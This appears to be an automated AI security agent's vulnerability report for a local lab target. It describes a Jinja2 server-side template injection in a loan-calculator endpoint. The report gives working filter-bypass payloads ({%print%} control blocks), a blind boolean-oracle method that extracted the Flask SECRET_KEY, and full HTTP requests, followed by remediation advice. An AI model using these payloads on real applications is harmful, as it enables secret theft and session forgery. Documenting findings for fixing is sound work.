# Tool Call Report: cybersecurity-risk

## Basic Info

- **Tool**: cybersecurity-risk
- **Task**: 1-9
- **Identifier**: ssti_jinja2_total_loan_payment
- **Call ID**: 3JDMK1ot7l5Q3cg0bFKvlkvtsFY

## Parameters

Parameter generation took **22.99s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "cybersecurity-risk",
  "identifier": "ssti_jinja2_total_loan_payments",
  "params": {
    "target": "http://127.0.0.1:32848/total_loan_payments",
    "title": "Jinja2 SSTI 模板注入 / Jinja2 Server-Side Template Injection",
    "type": "rce",
    "severity": "high",
    "summary": "/total_loan_payments 端点的 principal GET 参数被直接嵌入 Jinja2 模板渲染上下文。输入过滤器仅拦截连续模式 {{、}}、.、|、[、]、_，但 {% 和 %} 独立通过并进入模板解析器，可通过 {%print(expr)%} 构造任意表达式求值通道。已验证 {%print(7*7)%} 输出 49，确认表达式被执行。利用二进制 oracle（{%if COND%}{%print(1)%}{%endif%}{%print(7*7)%}）可盲提取任意字符串内容，已成功提取 Flask SECRET_KEY（your_secret_key），具备 session 伪造能力。",
    "parameter": "principal (GET query parameter)",
    "payload": "{%print(7*7)%}"
  }
}
```

<|TOOL_PARAM_evidence_yC83J|>
## 1. SSTI 确认探针

请求: GET /total_loan_payments?principal={%print(7*7)%}&payment=212.47&term=60
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI

响应: HTTP/1.1 200 OK
Body: { "loan_principal": "49" ,"monthly_payment": "212.47", "loan_term_amount": "60", "total_loan_payments": "12748.2" }

表达式 7*7 被 Jinja2 求值为 49 并写入 JSON 输出字段，证实渲染行为存在。

## 2. 过滤器精确画像

拦截模式（字符级）: {{, }}, .(点号), |(管道符), [(左方括号), ](右方括号), _(下划线)
通过模式: 单{, 单}, %, {%(控制结构), %}(控制结构结束), ', (, ), *, +, 字母, 数字

## 3. 控制结构可用性验证

- {%for i in 'ab'%}{%print(7*7)%}{%endfor%} → 输出 "4949" (循环正常)
- {%if 1==1%}{%print(99)%}{%endif%}{%print(1)%} → 输出 "991" (条件分支正常)
- {%set x=7*7%}{%print(x)%} → 输出 "49" (变量赋值正常)

## 4. 二进制 oracle 提取 SECRET_KEY

方法: {%if COND%}{%print(1)%}{%endif%}{%print(7*7)%} → 条件真输出"149", 条件假输出"49"
利用此 oracle 对 '%(SECRET_KEY)s' % config 逐字符比对，提取结果: your_secret_key (16字符)

## 5. 沙箱限制

不可用函数: len(), ord(), getattr(), attr(), sum(), open() (均返回500)
不可用访问: 属性链(.被阻断), item访问([]被阻断), 管道过滤器(|被阻断)
include/extends: 限制在templates目录, 无法路径遍历
<|TOOL_PARAM_evidence_END_yC83J|>

<|TOOL_PARAM_request_yC83J|>
GET /total_loan_payments?principal=%7B%25print%287%2A7%29%25%7D&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32848
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI

<|TOOL_PARAM_request_END_yC83J|>

<|TOOL_PARAM_response_yC83J|>
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8

        { "loan_principal": "49" ,"monthly_payment": "212.47", "loan_term_amount": "60", "total_loan_payments": "12748.2" }
<|TOOL_PARAM_response_END_yC83J|>

<|TOOL_PARAM_solution_yC83J|>
1. 禁止将用户输入直接拼接进模板字符串，使用 render_template_string 时传入变量而非格式化字符串
2. 对模板引擎输出进行独立过滤（当前仅过滤输入，未覆盖 {% %} 控制结构）
3. 使用 Jinja2 SandboxedEnvironment 并对不可信模板执行 sandbox 模式
4. 将 JSON 构建逻辑从模板层移除，改用 Python 字典序列化（json.dumps）
<|TOOL_PARAM_solution_END_yC83J|>
``````````

### Parsed Parameters (YAML)

``````````yaml
evidence: |-
    ## 1. SSTI 确认探针

    请求: GET /total_loan_payments?principal={%print(7*7)%}&payment=212.47&term=60
    Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI

    响应: HTTP/1.1 200 OK
    Body: { "loan_principal": "49" ,"monthly_payment": "212.47", "loan_term_amount": "60", "total_loan_payments": "12748.2" }

    表达式 7*7 被 Jinja2 求值为 49 并写入 JSON 输出字段，证实渲染行为存在。

    ## 2. 过滤器精确画像

    拦截模式（字符级）: {{, }}, .(点号), |(管道符), [(左方括号), ](右方括号), _(下划线)
    通过模式: 单{, 单}, %, {%(控制结构), %}(控制结构结束), ', (, ), *, +, 字母, 数字

    ## 3. 控制结构可用性验证

    - {%for i in 'ab'%}{%print(7*7)%}{%endfor%} → 输出 "4949" (循环正常)
    - {%if 1==1%}{%print(99)%}{%endif%}{%print(1)%} → 输出 "991" (条件分支正常)
    - {%set x=7*7%}{%print(x)%} → 输出 "49" (变量赋值正常)

    ## 4. 二进制 oracle 提取 SECRET_KEY

    方法: {%if COND%}{%print(1)%}{%endif%}{%print(7*7)%} → 条件真输出"149", 条件假输出"49"
    利用此 oracle 对 '%(SECRET_KEY)s' % config 逐字符比对，提取结果: your_secret_key (16字符)

    ## 5. 沙箱限制

    不可用函数: len(), ord(), getattr(), attr(), sum(), open() (均返回500)
    不可用访问: 属性链(.被阻断), item访问([]被阻断), 管道过滤器(|被阻断)
    include/extends: 限制在templates目录, 无法路径遍历
parameter: principal (GET query parameter)
payload: '{%print(7*7)%}'
request: |
    GET /total_loan_payments?principal=%7B%25print%287%2A7%29%25%7D&payment=212.47&term=60 HTTP/1.1
    Host: 127.0.0.1:32848
    Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI
response: |-
    HTTP/1.1 200 OK
    Content-Type: text/html; charset=utf-8

            { "loan_principal": "49" ,"monthly_payment": "212.47", "loan_term_amount": "60", "total_loan_payments": "12748.2" }
severity: high
solution: |-
    1. 禁止将用户输入直接拼接进模板字符串，使用 render_template_string 时传入变量而非格式化字符串
    2. 对模板引擎输出进行独立过滤（当前仅过滤输入，未覆盖 {% %} 控制结构）
    3. 使用 Jinja2 SandboxedEnvironment 并对不可信模板执行 sandbox 模式
    4. 将 JSON 构建逻辑从模板层移除，改用 Python 字典序列化（json.dumps）
summary: /total_loan_payments 端点的 principal GET 参数被直接嵌入 Jinja2 模板渲染上下文。输入过滤器仅拦截连续模式 {{、}}、.、|、[、]、_，但 {% 和 %} 独立通过并进入模板解析器，可通过 {%print(expr)%} 构造任意表达式求值通道。已验证 {%print(7*7)%} 输出 49，确认表达式被执行。利用二进制 oracle（{%if COND%}{%print(1)%}{%endif%}{%print(7*7)%}）可盲提取任意字符串内容，已成功提取 Flask SECRET_KEY（your_secret_key），具备 session 伪造能力。
target: http://127.0.0.1:32848/total_loan_payments
title: Jinja2 SSTI 模板注入 / Jinja2 Server-Side Template Injection
type: rce
``````````

## Execution Result

(empty)

## STDOUT

``````````
[risk][HIGH] Jinja2 Server-Side Template Injection | URL: http://127.0.0.1:32848/total_loan_payments | Type: rce
``````````

## STDERR

(empty)
